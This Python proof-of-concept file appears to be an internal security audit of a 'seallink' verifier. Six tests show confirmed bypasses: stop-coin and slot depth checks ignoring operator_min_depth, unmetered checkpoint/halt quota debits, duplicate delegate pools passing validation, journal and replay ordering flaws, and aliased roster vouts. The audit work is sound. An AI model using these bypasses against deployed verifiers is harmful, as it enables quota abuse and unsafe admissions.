#!/usr/bin/env python3
"""
PoC 07: Row Stop-Coin Depth Bypass, Quota `unit=="starts"` Bypass, Duplicate
`delegate.pools[]`, `admit_and_reserve` Replay/Journal Ordering Flaws,
`0x0f` Duplicate `new_vacant_vout` Aliasing, and `trace_slot` Depth Bypass.

Confirms six concrete vulnerabilities in tools/seallink_verifier.py & tools/seallink_ref.py:
  7A (HIGH): Row stop_outpoint checks in _verify_backing_grant_chain (lines 9695-9709)
     and _validate_session_backing_grant (lines 10692-10709) NEVER enforce
     max(root_gp.min_depth, operator_min_depth), violating SPEC-02 §6.1 ("Every
     standard revocable seal (... row stop coin) follows this deterministic state
     table with effective_depth = max(required_depth, operator_min_depth)").
     A depth-1 unspent stop coin is ADMITTED even when operator_min_depth=6!
  7B (HIGH/MEDIUM): compute_quota_debit (lines 644-646) omits `quota["unit"] == "starts"`
     required by registry/constraints.json:75. Consequently, `agent/session` with
     `op="checkpoint"` or `op="halt"` is charged 0 against ALL `seallink/count`
     quotas (e.g., unit="operations" or "requests"), allowing unlimited
     checkpoint/halt invocations past hard count caps!
  7C (MEDIUM): Step 9b (_check_wire_semantics_post_key, lines 1584-1606) rejects
     duplicate quota tuples in cap.quotas[] and session-open.quotas[], but omits
     delegate.pools[]. check_whole_parent_budget_r85 (seallink_ref.py:2525-2528)
     uses a dict comprehension where the last duplicate silently overwrites the
     first, creating cross-implementation R8.5 divergence!
  7D (MEDIUM): admit_and_reserve ordering bugs (lines 8973-9029):
     (i)  For key/group recipients, Step 3c runs BEFORE Step 5 _check_journal ->
          a FENCED (JOURNAL_FENCED) or wrong-chain (CHAIN_MISMATCH) journal
          still returns cached ADMIT instead of failing closed!
     (ii) For named recipients, Step 11a replay/crash recovery runs AFTER
          Step 6a/10 -> a crashed UNCERTAIN named-recipient invocation returns
          REFUSE (GRANT_WINDOW_CLOSED / SEAL_SPENT) instead of UNCERTAIN once
          the grant expires/closes; AND a completed single-use named-recipient
          invocation returns INVOKE_REPLAY at Step 6a instead of returning its
          cached receipt!
  7E (MEDIUM): check_guardian_policy_consistency (seallink_ref.py:2666-2713)
     never checks pairwise distinctness of new_vacant_vout across slots[] or
     against next_roster_vout in seallink-guardian-roster/1 (0x0f), allowing
     aliased slot/roster outpoints to pass wire validation!
  7F (MEDIUM): verify_origin_and_status trace_slot (lines 5311, 5341) accepts
     active -> vacant and pending_delay -> vacant transitions at depth 1 even
     when operator_min_depth=6 (violating universal operator_min_depth floor).
"""

from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def _h32(label: str) -> str:
    return sl.sha256(f"poc07:{label}".encode("utf-8")).hex()


def _kp(label: str) -> dict:
    sk = sl.deterministic_privkey(f"poc07:{label}")
    return {"sk": sk, "xonly": sl.xonly_pubkey(sk), "comp": sl.compressed_pubkey(sk)}


def _spk_hex(pol: dict) -> str:
    return sl.compile_script_policy(pol)[0].hex()


def test_7a_stop_coin_ignores_operator_min_depth() -> None:
    df = rm._delegation_fx(notary_mode="optional_stop", with_stop=True)
    chain = df["chain"]
    # Move stop coin tx to confirmed_height == tip_height (depth = 1 < operator_min_depth = 6)!
    parent_gp = df["bundle"]["grants"][0]["payload"]
    stop_txid = parent_gp["delegate"]["groups"][0]["ranges"][0]["stop_txid"]
    chain["txs"][stop_txid]["confirmed_height"] = chain["tip_height"]  # depth = 1!

    v = sv.Tier1Verifier(operator_min_depth=6)
    j = sv.FencedJournal(_h32("j-7a"))
    res = v.admit_and_reserve(
        df["invocation"], df["bundle"], sv.ChainView(chain), j, df["executor_cfg"],
        actual_message_meta=df.get("actual_message_meta"),
    )
    assert res.verdict == "ADMIT", f"Expected shallow stop-coin depth bypass ADMIT, got {res}"
    print("[CONFIRMED 7A HIGH] Row stop_outpoint at depth=1 ADMITTED with operator_min_depth=6 (violates SPEC-02 §6.1)!")


def test_7b_compute_quota_debit_ignores_unit_starts() -> None:
    q_ops = {"kind": "seallink/count", "max": "1", "resource": "station:id/host:s1", "unit": "operations", "window": "seconds:3600"}
    q_starts = {"kind": "seallink/count", "max": "1", "resource": "station:id/host:s1", "unit": "starts", "window": "seconds:3600"}

    # registry/constraints.json:75 -> 0 ONLY when unit == "starts" AND op in ("checkpoint", "halt"), else 1!
    amt_starts, _ = sv.compute_quota_debit("agent/session", {"op": "checkpoint"}, q_starts)
    amt_ops_cp, _ = sv.compute_quota_debit("agent/session", {"op": "checkpoint"}, q_ops)
    amt_ops_halt, _ = sv.compute_quota_debit("agent/session", {"op": "halt"}, q_ops)
    assert amt_starts == 0
    assert amt_ops_cp == 0 and amt_ops_halt == 0, f"Expected 0 bug, got {amt_ops_cp}, {amt_ops_halt}"
    print("[CONFIRMED 7B HIGH/MEDIUM] compute_quota_debit ignores quota['unit']=='starts' (registry/constraints.json:75):")
    print(f"  agent/session op='checkpoint' against unit='operations' (max=1) charged: {amt_ops_cp} (expected 1 -> unlimited bypass!)")
    print(f"  agent/session op='halt'       against unit='operations' (max=1) charged: {amt_ops_halt} (expected 1 -> unlimited bypass!)")


def test_7c_duplicate_delegate_pools_silent_last_wins() -> None:
    df = rm._delegation_fx(notary_mode="none", with_stop=False)
    parent_gp = copy.deepcopy(df["bundle"]["grants"][0]["payload"])
    # Put TWO duplicate pool entries for the exact same (kind, resource, unit, window):
    # First says max="1" (would FAIL R8.5 since rows*cap > 1), second says max="1000" (silently overwrites!).
    q_base = parent_gp["delegate"]["pools"][0]
    q_small = copy.deepcopy(q_base)
    q_small["max"] = "1"
    q_big = copy.deepcopy(q_base)
    q_big["max"] = "1000"
    parent_gp["delegate"]["pools"] = [q_small, q_big]
    # Keep root cap >= 1000 so only pool duplicate is tested
    for cap in parent_gp["capabilities"]:
        for cq in cap.get("quotas", []):
            if (cq["kind"], cq["resource"], cq["unit"], cq["window"]) == (q_base["kind"], q_base["resource"], q_base["unit"], q_base["window"]):
                cq["max"] = "1000"
    # Sign parent grant and check Step 9b wire validation + R8.5:
    parent_env = sl.sign_envelope(parent_gp, [df["_keys"]["alice_gr"]["sk"]])
    v = sv.Tier1Verifier()
    ok_wire, res_wire = v.verify_wire_bytes(sl.jcs_encode(parent_env))
    assert ok_wire is True, f"Expected duplicate delegate.pools[] to bypass Step 9b, got {res_wire}"
    ok_r85, r85_err = sl.check_whole_parent_budget_r85(parent_gp["delegate"], parent_capabilities=parent_gp["capabilities"])
    assert ok_r85 is True, f"Expected R8.5 last-wins pass, got {r85_err}"
    print("[CONFIRMED 7C MEDIUM] Duplicate quota tuples in delegate.pools[] bypass Step 9b (WIRE_CONSTRAINT):")
    print("  delegate.pools = [max='1', max='1000'] -> verify_wire_bytes=OK, R8.5=OK (last-wins overwrite!)")


def test_7d_admit_and_reserve_step3c_before_step5_and_named_step11a_after_step10() -> None:
    # --- 7D-i: Key-mode recipient gets cached ADMIT even when journal is FENCED (JOURNAL_FENCED)! ---
    fx = rm._base_invocation_fixture()
    chain = fx["chain"]
    gp = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp["recipient"] = {"key": fx["_keys"]["agent_req"]["xonly"], "mode": "key"}
    rm._reanchor_grant(fx, gp)
    v = sv.Tier1Verifier()
    j = sv.FencedJournal(_h32("j-7di"))

    p1 = v.admit_and_reserve(
        fx["invocation"], fx["bundle"], sv.ChainView(chain), j, fx["executor_cfg"],
        actual_message_meta=fx["actual_message_meta"],
    )
    assert p1.verdict == "ADMIT"
    # Commit receipt so invocation_id is terminal & cached:
    inv_p = fx["invocation"]["payload"]
    inv_id = sl.object_id(inv_p)
    rcpt_p = {
        "action": inv_p["action"],
        "executor_name": fx["executor_cfg"]["name"],
        "genesis": rm.GENESIS_MAIN,
        "grant_id": inv_p["proof_path"][-1]["grant_id"],
        "invocation_id": inv_id,
        "network": "main",
        "outcome": "executed",
        "recorded_at": chain["now"],
        "result_sha256": _h32("res-7di"),
        "settlements": [],
        "tip_hash": chain["tip_hash"],
        "tip_height": chain["tip_height"],
        "type": "seallink-receipt/1",
    }
    rcpt_env = sl.sign_envelope(rcpt_p, [fx["_keys"]["host_rcpt"]["sk"]])
    p2 = v.commit_result(rcpt_env, j, fx["executor_cfg"], invocation_id=inv_id, grant_id=inv_p["proof_path"][-1]["grant_id"])
    assert p2.verdict == "ADMIT"

    # Now FENCE the journal (another replica took over write_token)!
    j.write_token_active = False
    assert v._check_journal(j) == "JOURNAL_FENCED"

    # Replay the key-mode invocation on the FENCED journal:
    # Step 3c runs BEFORE Step 5 _check_journal -> returns ADMIT instead of REFUSE(JOURNAL_FENCED)!
    res_fenced = v.admit_and_reserve(
        fx["invocation"], fx["bundle"], sv.ChainView(chain), j, fx["executor_cfg"],
        actual_message_meta=fx["actual_message_meta"],
    )
    assert res_fenced.verdict == "ADMIT", f"Expected fenced-journal cached ADMIT bug, got {res_fenced}"
    print("[CONFIRMED 7D-i MEDIUM] Key-mode Step 3c runs before Step 5 _check_journal:")
    print(f"  Journal state = JOURNAL_FENCED, yet admit_and_reserve returned {res_fenced.verdict} (cached receipt)!")

    # --- 7D-ii: Named recipient crashed UNCERTAIN loses crash recovery once grant expires! ---
    fx2 = rm._base_invocation_fixture()
    chain2 = fx2["chain"]
    rname = fx2["bundle"]["recipient_manifest"]["owner"]
    rnrec = chain2["names"][rname]
    gp2 = copy.deepcopy(fx2["bundle"]["grants"][0]["payload"])
    gp2["recipient"] = {
        "mode": "name",
        "name": rname,
        "owner_policy": rnrec["updates"][-1]["owner_policy"],
        "registration": rnrec["registration"],
    }
    rm._reanchor_grant(fx2, gp2)
    j2 = sv.FencedJournal(_h32("j-7dii"))
    p1_n = v.admit_and_reserve(
        fx2["invocation"], fx2["bundle"], sv.ChainView(chain2), j2, fx2["executor_cfg"],
        actual_message_meta=fx2["actual_message_meta"],
    )
    assert p1_n.verdict == "ADMIT" and p1_n.outcome == "reserved"
    # Simulate executor crash before commit_result; grant window closes before client retries!
    rm.sync_chain_tip(chain2, height=gp2["not_after_height"] + 5)
    res_retry_after_exp = v.admit_and_reserve(
        fx2["invocation"], fx2["bundle"], sv.ChainView(chain2), j2, fx2["executor_cfg"],
        actual_message_meta=fx2["actual_message_meta"],
    )
    # BUG: Returns REFUSE(GRANT_WINDOW_CLOSED) instead of outcome='uncertain' (client thinks effect didn't happen and double-spends/retries elsewhere)!
    assert res_retry_after_exp.verdict == "REFUSE" and res_retry_after_exp.refusal_code == "GRANT_WINDOW_CLOSED"
    print("[CONFIRMED 7D-ii MEDIUM] Named-recipient Step 11a runs after Step 10 -> crashed UNCERTAIN invocation reports REFUSE:")
    print(f"  Unsettled reservation exists, grant expired -> returned {res_retry_after_exp.verdict}({res_retry_after_exp.refusal_code}) instead of outcome='uncertain'!")


def test_7e_0x0f_duplicate_new_vacant_vout_and_next_roster_vout_aliasing() -> None:
    of = rm._base_origin_fixture()
    origin_p = of["origin_bundle"]["origin"]["payload"]
    gp_o = origin_p["guardian_policy"]
    vac_pol = gp_o["roster_seal"]["script_policy"]

    # Build a seallink-guardian-roster/1 (0x0f) where slot 1, slot 2, AND next_roster_vout ALL alias vout=0!
    roster_p = {
        "arbiter_pk": gp_o["arbiter_pk"],
        "challenger_pk": gp_o["challenger_pk"],
        "disposer_pk": gp_o["disposer_pk"],
        "effective_delay_blocks": 144,
        "genesis": rm.GENESIS_MAIN,
        "issuer": origin_p["issuer"],
        "network": "main",
        "next_roster_policy": vac_pol,
        "next_roster_vout": 0,  # ALIASES slot 1 AND slot 2!
        "origin_id": of["_origin_id"],
        "prev_revision": 1,
        "prev_roster_outpoint": {"txid": gp_o["roster_seal"]["txid"], "vout": 0},
        "quorums": gp_o["quorums"],
        "revision": 2,
        "revision_size": 2,
        "slots": [
            {"action": "new_vacant", "new_vacant_policy": vac_pol, "new_vacant_vout": 0, "slot": 1},
            {"action": "new_vacant", "new_vacant_policy": vac_pol, "new_vacant_vout": 0, "slot": 2},
        ],
        "type": "seallink-guardian-roster/1",
    }
    roster_env = sl.sign_envelope(roster_p, [of["_keys"]["reg_cred"]["sk"]])
    v = sv.Tier1Verifier()
    ok_w, res_w = v.verify_wire_bytes(sl.jcs_encode(roster_env))
    assert ok_w is True, f"Expected aliased 0x0f vout bug to pass wire check, got {res_w}"
    ok_c, code_c = sl.check_guardian_policy_consistency(roster_p, prev_roster=gp_o)
    assert ok_c is True, f"Expected aliased 0x0f vout bug to pass consistency check, got {code_c}"
    print("[CONFIRMED 7E MEDIUM] seallink-guardian-roster/1 allows next_roster_vout == slot[1].new_vacant_vout == slot[2].new_vacant_vout == 0:")
    print(f"  verify_wire_bytes = {ok_w}, check_guardian_policy_consistency = {ok_c}!")


def test_7f_trace_slot_active_to_vacant_ignores_operator_min_depth() -> None:
    of = rm._base_origin_fixture()
    chain = of["chain"]
    ob = of["origin_bundle"]
    gp_o = ob["origin"]["payload"]["guardian_policy"]
    vac_spk = _spk_hex(gp_o["roster_seal"]["script_policy"])

    # Spend slot 1's active outpoint -> vacant at confirmed_height == tip_height (depth = 1 < operator_min_depth = 6)!
    g1_init_txid = rm._h32("og1-init-0x12")
    vac_txid = _h32("slot1-active-to-vacant-shallow")
    chain["txs"][g1_init_txid]["outputs"]["0"]["spent_by_txid"] = vac_txid
    chain["txs"][vac_txid] = {
        "confirmed_height": chain["tip_height"],  # depth = 1!
        "inputs": [sv.make_segwit_input(g1_init_txid, 0)],
        "outputs": {"0": {"script_pubkey_hex": vac_spk}},
    }
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"], operator_min_depth=6)
    st, err = v.verify_origin_and_status(ob, sv.ChainView(chain))
    assert err is None and st is not None
    assert st["slots"][1]["state"] == "vacant" and st["slots"][1]["vacant_outpoint"] == {"txid": vac_txid, "vout": 0}
    print("[CONFIRMED 7F MEDIUM] trace_slot active->vacant transition accepted at depth=1 with operator_min_depth=6!")


if __name__ == "__main__":
    test_7a_stop_coin_ignores_operator_min_depth()
    test_7b_compute_quota_debit_ignores_unit_starts()
    test_7c_duplicate_delegate_pools_silent_last_wins()
    test_7d_admit_and_reserve_step3c_before_step5_and_named_step11a_after_step10()
    test_7e_0x0f_duplicate_new_vacant_vout_and_next_roster_vout_aliasing()
    test_7f_trace_slot_active_to_vacant_ignores_operator_min_depth()
    print("\nALL PoC 07 EXPLOITS CONFIRMED.")
